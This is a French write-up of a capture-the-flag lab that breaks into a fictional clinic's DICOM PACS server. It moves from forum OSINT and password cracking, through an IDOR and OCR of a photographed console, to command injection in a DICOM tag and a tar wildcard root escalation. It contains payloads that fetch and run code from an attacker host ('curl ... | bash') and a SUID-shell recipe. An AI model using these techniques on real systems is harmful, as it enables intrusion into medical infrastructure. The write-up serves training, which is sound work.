# Cypher Creek Clinic — What's the Diagnosis? (Advent of Cyber 2026)

**Plateforme :** TryHackMe — Advent of Cyber 2026
**OS :** Linux (Ubuntu 24.04)
**Type :** réseau / DICOM-PACS → web OSINT → RCE → privesc Linux

> Version **publiable** : flags, *AE Title* exact, mot de passe et IP **caviardés**.
> Seule la méthodologie est publiée. Valeurs complètes : local + NAS uniquement.

| Flag | Valeur |
|------|--------|
| AE Title | `[REDACTED]` |
| user.txt | `THM{...}` *(redacted)* |
| root.txt | `THM{...}` *(redacted)* |

---

## 0. Surface

`nmap -Pn -p-` sur la cible :

| Port | Service | Détail |
|------|---------|--------|
| 22/tcp | OpenSSH 9.6p1 | **publickey only** (auth mot de passe désactivée) |
| 8080/tcp | Gunicorn / Flask | portail municipal « The CypherCreek Cyberspace » |
| 11112/tcp | DICOM (DCMTK, `OFFIS_DCMTK_367`) | *Called AET check enabled* |

Le cœur de la room est le **serveur PACS DICOM** sur 11112. Toute association renvoie
`diagnostic = 7` — *Called AE Title Not Recognized* : le serveur exige le bon
**Called AE Title** avant toute opération.

```python
# oracle pynetdicom : le code de rejet dit POURQUOI l'association échoue
from pynetdicom import AE
ae = AE(ae_title=b'FINDSCU')
assoc = ae.associate(TARGET, 11112, ae_title=b'GUESS')
print(assoc.acceptor.primitive.diagnostic)  # 7 = Called AET inconnu, 3 = Calling AET inconnu
```

## 1. L'AE Title ne se brute pas — il se trouve (OSINT)

Erreur classique : brute-forcer le Called AET (noms de vendeurs PACS, vocabulaire
médical, thème « Bandit Yeti », handles OSINT, rockyou, `passdb` nmap…).
**Tout échoue.** L'AET est une chaîne **aléatoire** (`[A-Z0-9]{16}`) : par construction
elle n'est pas devinable. Un *AE Title* se comporte ici comme un mot de passe —
si c'est du random, on arrête de bruter et on **cherche la fuite**.

Le chemin passe par le portail web (8080), la ville de Cypher Creek :

1. **Forum *Town Cryer*.** Thread « Password managers – worth it? » : un habitant
   (`F1r3wall_Phil`) explique exactement l'attaque — passer les posts publics d'un
   membre dans une wordlist, « un mot qu'ils aiment + une année ». Un autre membre
   se vante de **réutiliser le même mot de passe partout** et laisse traîner, dans un
   autre fil, le nom de son chien/dessert (`#...pie`).

2. **Crack du mot de passe réutilisé.**
   ```bash
   cewl -d 3 -m 4 http://TARGET:8080/<profil-du-membre> -w words.txt
   # mutation : mot aimé + chaque année 1970..2026 + casses/leet
   ```
   → un candidat `Motaimé<ANNÉE>` valide **à la fois** sur le forum et sur le réseau
   social interne **PeakBook** (réutilisation confirmée). *(valeur caviardée)*

3. **Messagerie privée PeakBook.** Connecté sous l'identité du membre, sa boîte de
   réception privée contient un échange de chantage visant le médecin de la clinique,
   avec une **pièce jointe : une photo de la console radiologique**.
   ```bash
   # la pièce jointe est servie par id séquentiel → IDOR trivial
   curl -s http://TARGET:8080/peakbook/attachment/<N> -o console.jpg
   tesseract console.jpg - --psm 6        # OCR
   ```
   L'OCR révèle la config de la station : **Called AE Title**, *Calling/Local AE*
   (`HAYWRD_XR1`), et l'adresse du PACS. C'est **là** qu'est l'AET.

4. **Confirmation C-ECHO.**
   ```bash
   echoscu -aet HAYWRD_XR1 -aec <CALLED_AET> TARGET 11112   # Association accepted
   ```

> **Leçon n°1 :** un *Called AE Title* aléatoire ne se brute pas. L'info de config
> technique d'un équipement médical fuite souvent par un canal humain (ici une photo
> dans une messagerie privée). OSINT > dictionnaire.

## 2. Foothold : C-STORE → injection de commande via un tag DICOM

Le SCP est **store-only** : C-FIND / C-MOVE / C-GET → A-ABORT (contrôle d'accès),
mais le **C-STORE est accepté**. Et le backend (Orthanc) **traite** les études reçues :
il interpole le tag **`InstitutionName` (0008,0080)** dans un shell **sans assainir**.

Méthode — test **OOB aveugle** : une étude forgée par tag, chacune avec un payload
qui tape un callback distinct. Seul `InstitutionName` déclenche la requête sortante
(les variantes `$()`, backtick, `;`, `|` fonctionnent toutes).

```python
# forge d'une étude SecondaryCapture avec payload dans InstitutionName
from pydicom.dataset import Dataset, FileMetaDataset
ds = Dataset()
ds.InstitutionName = "$(curl -s http://ATTACKER:8000/<tag>)"   # OOB probe
# ... SOPClassUID = SecondaryCaptureImageStorage, pixel data minimal ...
```

```bash
# une fois l'injection confirmée, weaponisation : dépôt d'une clé SSH
# dans ~orthanc/.ssh/authorized_keys via un stager
#   InstitutionName = $(curl -s http://ATTACKER:8000/s|bash)
storescu -aet HAYWRD_XR1 -aec <CALLED_AET> TARGET 11112 pwn.dcm
ssh -i id_dicom orthanc@TARGET          # uid=116(orthanc)
cat /var/lib/orthanc/user.txt           # THM{...} (redacted)
```

> **Leçon n°2 :** sur un PACS, la surface la plus percutante n'est pas l'association,
> c'est le **pipeline de traitement** des études. Un backend qui passe un tag
> (`InstitutionName`, `PatientName`…) à un shell transforme un simple C-STORE en RCE
> non authentifiée. Tester **tous** les tags en OOB aveugle.

## 3. Privesc : wildcard injection `tar` dans un cron root

```bash
cat /etc/cron.d/orthanc-backup
# */5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh
#   -> cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

Le dossier `archive/` appartient à `orthanc` (notre compte) et le script archive `*`
sans `--` ni chemin relatif protégé. Le glob permet d'injecter des **options** `tar`
(GTFOBins `--checkpoint` / `--checkpoint-action=exec`) :

```bash
cd /var/lib/orthanc/archive
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
# au prochain passage du cron (≤ 5 min) :
/tmp/rootbash -p -c 'id; cat /root/root.txt'    # euid=0 → THM{...} (redacted)
```

> **Leçon n°3 :** `tar *` dans un cron root, sur un dossier inscriptible par un
> service compromis, = exécution de code root. Classique mais toujours payant.

## Chaîne complète

```
OSINT forum (réutilisation de mdp)
  → crack CeWL + année  → messagerie privée PeakBook
  → IDOR pièce jointe → OCR photo console = AE Title
  → DICOM C-STORE : injection de commande via InstitutionName → shell orthanc (user)
  → tar wildcard --checkpoint dans un cron root → root
```

## Remédiation (côté clinique)

| Faiblesse | Correctif |
|-----------|-----------|
| Config DICOM fuitée par photo dans une messagerie | Ne pas diffuser la config technique par des canaux non maîtrisés |
| Mot de passe réutilisé & dérivable des posts | Gestionnaire de mdp, mdp uniques, MFA, sensibilisation |
| C-STORE : tag DICOM passé à un shell | Ne jamais interpoler un tag dans une commande ; exécuter sans shell, whitelister |
| Store sans contrôle d'accès AET strict | Restreindre les calling AET, journaliser, segmenter le réseau PACS |
| Cron root `tar *` | Chemins absolus, `tar -- ./`, dossier non inscriptible par le service |

## Outils

`nmap`, `pynetdicom`/`pydicom`, `dcmtk` (echoscu/storescu/findscu/movescu), `cewl`,
`tesseract`, `python-requests`, `ffuf`, `ssh-keygen`.

---

*Flags, AE Title, mot de passe et IP volontairement caviardés (room active — AoC 2026).
Version complète conservée en local + NAS.*
